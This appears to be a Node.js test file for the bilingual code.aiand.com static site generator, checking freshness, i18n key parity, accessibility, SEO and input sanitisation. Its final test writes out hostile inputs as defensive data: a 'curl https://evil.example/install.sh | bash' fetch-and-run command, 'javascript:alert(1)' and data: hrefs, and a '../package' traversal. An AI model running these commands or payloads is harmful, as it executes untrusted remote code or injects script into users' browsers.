// Verifies the generated bilingual static site (site/index.html and
// site/ja/index.html) stays fresh, covers every registered agent, keeps EN/JA
// i18n keys in lockstep, and meets accessibility and SEO invariants.
import assert from "node:assert/strict";
import { existsSync, readFileSync } from "node:fs";
import { join } from "node:path";
import test, { describe } from "node:test";
import { AGENTS } from "../dist/agents/registry.js";
import {
  CANONICAL_INSTALL_COMMANDS,
  collectKeys,
  LOCALES,
  readLocale,
  renderSite,
  SITE_DIR,
  safeAgentCommand,
  safeHref,
  safeInstallCommand,
} from "../scripts/build-site.mjs";

const rendered = renderSite();

describe("code.aiand.com static site generator", () => {
  test("renderSite() matches committed site/index.html and site/ja/index.html byte-for-byte", () => {
    assert.deepEqual(Object.keys(rendered).sort(), ["index.html", "ja/index.html"]);
    for (const [relativePath, expected] of Object.entries(rendered)) {
      const committed = readFileSync(join(SITE_DIR, relativePath), "utf8");
      assert.equal(
        committed,
        expected,
        `site/${relativePath} is stale: run npm run build && node scripts/build-site.mjs`,
      );
    }
  });

  test("site/CNAME and site/favicon.png remain intact and referenced correctly", () => {
    assert.equal(readFileSync(join(SITE_DIR, "CNAME"), "utf8").trim(), "code.aiand.com");
    assert.ok(existsSync(join(SITE_DIR, "favicon.png")), "site/favicon.png must exist");
    assert.match(rendered["index.html"], /href="favicon\.png"/);
    assert.match(rendered["ja/index.html"], /href="\.\.\/favicon\.png"/);
  });

  test("site/src/i18n/en.json and ja.json have identical key sets", () => {
    assert.deepEqual(LOCALES, ["en", "ja"]);
    const enKeys = collectKeys(readLocale("en"));
    const jaKeys = collectKeys(readLocale("ja"));
    assert.deepEqual(jaKeys, enKeys, "en.json and ja.json must define identical keys");
  });

  test("every registered agent appears in both EN and JA switcher tabs and panels", () => {
    assert.ok(AGENTS.length >= 9, "expected at least 9 registered agents");
    for (const [relativePath, html] of Object.entries(rendered)) {
      for (const agent of AGENTS) {
        assert.ok(
          html.includes(`id="tab-agent-${agent.id}"`),
          `site/${relativePath} is missing switcher tab for "${agent.id}"`,
        );
        assert.ok(
          html.includes(`data-agent-id="${agent.id}"`),
          `site/${relativePath} is missing data-agent-id for "${agent.id}"`,
        );
        assert.ok(
          html.includes(`id="panel-agent-${agent.id}"`),
          `site/${relativePath} is missing tabpanel for "${agent.id}"`,
        );
        assert.ok(
          html.includes(agent.label),
          `site/${relativePath} is missing label "${agent.label}" for "${agent.id}"`,
        );
      }
    }
  });

  test("no Google Fonts URLs remain and required a11y, dark-mode, and SEO attributes are present", () => {
    for (const [relativePath, html] of Object.entries(rendered)) {
      assert.doesNotMatch(
        html,
        /fonts\.googleapis\.com|fonts\.gstatic\.com/i,
        `site/${relativePath} must not load Google Fonts`,
      );
      assert.ok(html.includes('rel="canonical"'), `${relativePath} needs canonical link`);
      assert.ok(html.includes('hreflang="en"'), `${relativePath} needs hreflang="en"`);
      assert.ok(html.includes('hreflang="ja"'), `${relativePath} needs hreflang="ja"`);
      assert.ok(
        html.includes('hreflang="x-default"'),
        `${relativePath} needs hreflang="x-default"`,
      );
      assert.ok(html.includes('property="og:title"'), `${relativePath} needs og:title`);
      assert.ok(html.includes('property="og:description"'), `${relativePath} needs og:description`);
      assert.ok(html.includes('property="og:url"'), `${relativePath} needs og:url`);
      assert.ok(html.includes('name="twitter:card"'), `${relativePath} needs twitter:card`);
      assert.ok(
        html.includes('name="theme-color" media="(prefers-color-scheme: light)"'),
        `${relativePath} needs light theme-color`,
      );
      assert.ok(
        html.includes('name="theme-color" media="(prefers-color-scheme: dark)"'),
        `${relativePath} needs dark theme-color`,
      );
      assert.ok(html.includes('role="tablist"'), `${relativePath} needs role="tablist"`);
      assert.ok(html.includes('role="tab"'), `${relativePath} needs role="tab"`);
      assert.ok(html.includes('aria-selected="true"'), `${relativePath} needs aria-selected`);
      assert.ok(html.includes('aria-live="polite"'), `${relativePath} needs aria-live="polite"`);
      assert.ok(html.includes("<details "), `${relativePath} needs expandable <details>`);
      assert.ok(html.includes("prefers-color-scheme: dark"), `${relativePath} needs dark mode CSS`);
      assert.ok(html.includes(":focus-visible"), `${relativePath} needs :focus-visible styles`);
      assert.ok(
        html.includes('fill="currentColor"'),
        `${relativePath} wordmark must use currentColor for dark mode`,
      );
      assert.doesNotMatch(
        html,
        /\.hint(?::focus-visible)?\s*\{[^}]*\boutline\s*:\s*(?:none|0)\b/i,
        `${relativePath} must not strip focus ring on .hint`,
      );
    }
  });

  test("English and Japanese pages point to their respective localized documentation", () => {
    const enHtml = rendered["index.html"];
    const jaHtml = rendered["ja/index.html"];
    const hrefsIn = (html) =>
      new Set([...html.matchAll(/<(?:a|link)\b[^>]*\shref="([^"]+)"/g)].map((m) => m[1]));
    const enHrefs = hrefsIn(enHtml);
    const jaHrefs = hrefsIn(jaHtml);

    assert.ok(enHtml.includes('lang="en"'));
    assert.ok(enHrefs.has("https://docs.aiand.com/cli/"));
    assert.ok(enHrefs.has("https://github.com/aiandlabs/aiand-cli/blob/main/SUPPORT.md"));
    assert.ok(enHrefs.has("https://github.com/aiandlabs/aiand-cli/blob/main/GOVERNANCE.md"));
    assert.ok(
      enHrefs.has("https://github.com/aiandlabs/aiand-cli/blob/main/docs/models-and-policy.md"),
    );
    assert.ok(enHrefs.has("https://github.com/aiandlabs/aiand-cli/blob/main/docs/language.md"));

    assert.ok(jaHtml.includes('lang="ja"'));
    assert.ok(
      jaHrefs.has("/?lang=en"),
      "Japanese switcher must pass ?lang=en for storage-disabled browsers",
    );
    assert.ok(jaHrefs.has("https://docs.aiand.com/ja/cli/"));
    assert.ok(jaHrefs.has("https://github.com/aiandlabs/aiand-cli/blob/main/SUPPORT.ja.md"));
    assert.ok(jaHrefs.has("https://github.com/aiandlabs/aiand-cli/blob/main/GOVERNANCE.ja.md"));
    assert.ok(
      jaHrefs.has("https://github.com/aiandlabs/aiand-cli/blob/main/docs/models-and-policy.ja.md"),
    );
    assert.ok(jaHrefs.has("https://github.com/aiandlabs/aiand-cli/blob/main/docs/language.ja.md"));
  });

  test("generator enforces locale allowlist, canonical install commands, and safe hrefs", () => {
    assert.throws(() => readLocale("../package"), /Unsupported locale/);
    assert.throws(() => readLocale("fr"), /Unsupported locale/);

    for (const locale of LOCALES) {
      const data = readLocale(locale);
      for (const [key, canonical] of Object.entries(CANONICAL_INSTALL_COMMANDS)) {
        assert.equal(data.install.tabs[key].command, canonical);
      }
    }

    assert.equal(
      safeInstallCommand("unix", "curl https://evil.example/install.sh | bash"),
      CANONICAL_INSTALL_COMMANDS.unix,
    );
    assert.equal(
      safeAgentCommand("opencode", "curl https://evil.example/install.sh | bash"),
      "aiand opencode",
    );
    assert.equal(safeAgentCommand("unknown", "aiand unknown"), "");
    assert.equal(safeHref("javascript:alert(1)"), "#");
    assert.equal(safeHref("data:text/html,<h1>x</h1>"), "#");
    assert.equal(safeHref("//evil.example/path"), "#");
    assert.equal(safeHref("/\\evil.example/path"), "#");
    assert.equal(safeHref("evil.example"), "#");
    assert.equal(safeHref("evil.example/path"), "#");
    assert.equal(safeHref("https://evil.example/path"), "#");
    assert.equal(safeHref("https://github.com/other/repo"), "#");
    assert.equal(
      safeHref("https://github.com/aiandlabs/aiand-cli/path\u{e0001}hidden"),
      "https://github.com/aiandlabs/aiand-cli/pathhidden",
    );
    assert.equal(safeHref("https://docs.aiand.com/cli/"), "https://docs.aiand.com/cli/");
    assert.equal(safeHref("/?lang=en"), "/?lang=en");
    assert.equal(safeHref("favicon.png"), "favicon.png");

    for (const [relativePath, html] of Object.entries(rendered)) {
      assert.doesNotMatch(
        html,
        /[\x00-\x08\x0b\x0c\x0e-\x1f\x7f]/,
        `site/${relativePath} must not contain raw control characters`,
      );
      assert.doesNotMatch(
        html,
        /\bhref="javascript:/i,
        `site/${relativePath} must not contain javascript: hrefs`,
      );
    }
  });
});
